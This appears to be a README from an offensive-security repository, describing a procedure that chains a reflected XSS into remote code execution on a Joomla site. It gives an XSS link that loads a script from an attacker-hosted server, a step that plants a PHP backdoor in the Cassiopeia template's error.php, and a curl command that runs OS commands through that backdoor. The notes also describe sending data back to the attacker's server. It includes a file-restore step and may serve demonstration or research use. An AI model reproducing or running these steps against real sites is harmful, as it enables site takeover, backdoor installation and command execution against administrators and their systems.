# [AUTHN] Patch File (RCE)

## Test Environment

### Web Browsers (20261207)

* [x] Mozilla Firefox 161.0.1 (64-bit)
* [x] Google Chrome 158.0.8127.108 (64-bit)
* [x] Microsoft Edge 158.0.4370.61 (64-bit)

## Exploitation Steps

1. [setup exploit] change payload variable values (`patchFileJoomla.js`)

    `phpBdUri` - URI of PHP backdoor, to be installed on target site

    `joomlaUriPathWebRoot` - path to Joomla installation on the target system, with trailing backslash (e.g. `"/joomla/"`)

2. [setup exploit] setup web server (to serve the payload/backdoor)

    * **NOTE**: update/customize PHP backdoor in `bd.txt`

3. [social engineering attack] victim user (with administrative privileges) logs in

    http://192.168.5.19/administrator

4. [social engineering attack] victim user clicks link

    ```
    http://192.168.5.19/rxss.php?q=<script src=http://192.168.5.5/patchFileJoomla.js></script>
    ```

    * **NOTES**:
        * `192.168.5.19` - target Joomla site
        * `192.168.5.5` - web server hosting the payload
        * when fetching backdoor from attacker's web server, the request to `bd.txt` will contain `jformFilename` in the URI query
            * contains path required for RCE

5. [post exploit] execute OS command

    ```
    curl "http://192.168.5.19/templates/cassiopeia/error.php?pass=test&cmd=id"
    ```

    * **NOTE**: endpoint URI constructed based on exfiltrated data (obtained in previous step)

6. [restore file] restore file via GUI

    *Joomla ➔ System ➔ [Templates] Site Templates ➔ Cassiopeia Details and Files ➔ [tab] Editor ➔ /templates/cassiopeia - error.php ➔ (remove backdoor) ➔ Save & Close*

## Screenshot

* **NOTE**: the screenshot covers steps 1 to 5 from the "Exploitation Steps" section

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/02_Joomla/04_patchFile/01_screenshots/Joomla_-_patch_file_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/02_Joomla/04_patchFile/01_screenshots/Joomla_-_patch_file_-_1-1.png">
    </picture>
  </kbd>
</p>

## Video

https://github.com/user-attachments/assets/e80efadc-b573-4f9a-9f30-806967fd00a5
